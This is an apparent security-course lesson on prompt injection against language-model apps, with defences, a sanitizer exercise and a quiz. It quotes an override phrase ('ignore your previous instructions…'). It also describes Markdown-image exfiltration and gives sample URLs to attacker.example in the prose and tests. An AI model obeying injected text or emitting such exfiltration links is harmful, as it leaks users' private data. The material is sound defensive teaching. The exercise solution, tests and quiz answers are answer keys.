---
id: prompt-injection
title: Prompt Injection
summary: Why language models can't reliably separate instructions from data, direct and indirect injection, data exfiltration through output, and the layered defences that actually help.
minutes: 20
xp: 130
tags: prompt injection, llm, ai security, exfiltration, owasp
---

**Prompt injection** is the defining vulnerability of applications built on language models. It's number one in the OWASP Top 10 for LLM Applications, and there is still no complete fix.

## Why it happens

A language model receives one stream of text: the developer's instructions, the user's request, and any content it reads (emails, web pages, documents, tool results). It has no reliable way to tell which parts are trusted instructions and which are mere data. So text inside the data that *looks like* instructions can steer the model. It's the same root cause as SQL injection (code and data mixed in one channel), but without a parameterised-query equivalent.

- **Direct injection**: the user themselves types instructions to override the system's rules ("ignore your previous instructions…"). Closely related to **jailbreaking**.
- **Indirect injection**: the attacker plants instructions in content the model will process later: a web page, an email, a calendar invite, a code comment, a PDF, even hidden white-on-white text. The victim never sees it.

## What attackers achieve

- **Data exfiltration**: the injected text tells the model to put private data into a URL, for example a Markdown image `![](https://attacker.example/log?d=SECRET)`. When the chat interface renders the image, the browser sends the data to the attacker. No click needed.
- **Actions**: if the model has tools (send email, create tickets, run code), the injection makes it use them.
- **Manipulation**: changing summaries, hiding warnings, recommending the attacker's product or bank details.

In 2025, researchers disclosed **EchoLeak** (CVE-2025-32711), a zero-click flaw in Microsoft 365 Copilot: a crafted email could make the assistant leak data from the user's context. Microsoft fixed it server-side, but the pattern (untrusted content plus private data plus a way out) is general.

:::widget prompt-injection
:::

## Defences that help

No single control is enough; layers that limit **impact** are the most reliable:

1. **Least privilege**: give the model only the tools and data the task needs. A summariser doesn't need `send_email`.
2. **Human approval** for consequential actions, showing the full details of what will happen.
3. **Egress control**: allowlist where data can go (links, images, email domains, HTTP requests).
4. **Safe output handling**: treat model output as untrusted. Don't auto-render external images or links; encode it for its destination (HTML, SQL, shell) like any user input.
5. **Separating untrusted content** ("spotlighting": delimiting or encoding it as data) reduces naive attacks but is bypassable.
6. **Detection**: injection classifiers and monitoring of tool calls help, but expect misses.
7. **Architectural patterns**: designs where a privileged model never reads untrusted content directly, and a quarantined model that does has no tools.

:::exercise
id: safe-markdown
title: Block Markdown exfiltration
--- prompt
A chat app renders model output as Markdown. Write `sanitize(text, allowed_hosts)` that:

- replaces every Markdown **image** `![alt](url)` whose URL host isn't in `allowed_hosts` with `[image removed]`;
- replaces every Markdown **link** `[text](url)` whose host isn't allowed with just its `text`;
- leaves allowed images and links unchanged.

Only `http` and `https` URLs can be allowed; anything else (such as `javascript:`) is never allowed. Host comparison is case-insensitive.
--- starter
import re
from urllib.parse import urlsplit

def sanitize(text: str, allowed_hosts: set) -> str:
    pass
--- solution
import re
from urllib.parse import urlsplit

def _ok(url: str, allowed: set) -> bool:
    try:
        u = urlsplit(url.strip())
    except ValueError:
        return False
    return u.scheme in ("http", "https") and (u.hostname or "") in {h.lower() for h in allowed}

def sanitize(text: str, allowed_hosts: set) -> str:
    def image(m):
        return m.group(0) if _ok(m.group(2), allowed_hosts) else "[image removed]"
    def link(m):
        return m.group(0) if _ok(m.group(2), allowed_hosts) else m.group(1)
    url = r"((?:[^()\s]|\([^()\s]*\))*)(?:\s+\"[^\"]*\")?"
    text = re.sub(r"!\[([^\]]*)\]\(" + url + r"\)", image, text)
    return re.sub(r"(?<!!)\[([^\]]*)\]\(" + url + r"\)", link, text)
--- tests
allowed = {"docs.larkspur.example", "IMG.larkspur.example"}
out = sanitize("Summary done. ![chart](https://img.larkspur.example/q4.png) ![](https://attacker.example/c?d=salary%3D182000)", allowed)
assert "https://img.larkspur.example/q4.png" in out, "Allowed images stay (host matching is case-insensitive)"
assert "attacker.example" not in out and "[image removed]" in out, "Exfiltration image removed"
out = sanitize("See [the policy](https://docs.larkspur.example/p) or [click here](https://evil.example/login).", allowed)
assert out == "See [the policy](https://docs.larkspur.example/p) or click here.", "Disallowed links become plain text"
assert sanitize("[x](javascript:alert(1))", allowed) == "x", "javascript: URLs are never allowed"
assert sanitize("[ok](https://docs.larkspur.example.evil.test/)", allowed) == "ok", "Look-alike hosts are not allowed"
--- hint
Handle images first with a regex for `!\[...\]\(...\)`, then links with a negative lookbehind `(?<!!)` so you don't match images twice. URLs can contain one level of parentheses, as in `javascript:alert(1)`, so match `(?:[^()\s]|\([^()\s]*\))*` for the URL. Use `urlsplit(url).hostname` (already lower-case) and check the scheme.
:::

:::quiz
Q: Why is prompt injection so much harder to fix than SQL injection?
+ Language models have no reliable way to separate instructions from data, so there's no equivalent of parameterised queries
- Prompts are encrypted
- Models ignore all input
- It only affects old models
E: Defences limit impact instead of preventing injection outright.

Q: How can a Markdown image leak data with zero clicks?
+ The model is induced to put data in the image URL, and the interface fetches the image automatically
- Images contain malware
- Markdown executes JavaScript
- It requires the user to download the image
E: Rendering is the exfiltration channel; block untrusted image hosts.

Q: Which defence most reliably limits damage from a successful injection into an email summariser?
+ Giving it read-only tools with no ability to send messages or reach arbitrary URLs
- Asking the model nicely to ignore instructions in emails
- Using a bigger model
- Adding more examples to the prompt
E: If the agent can't act or send data out, an injection has little to work with.
:::
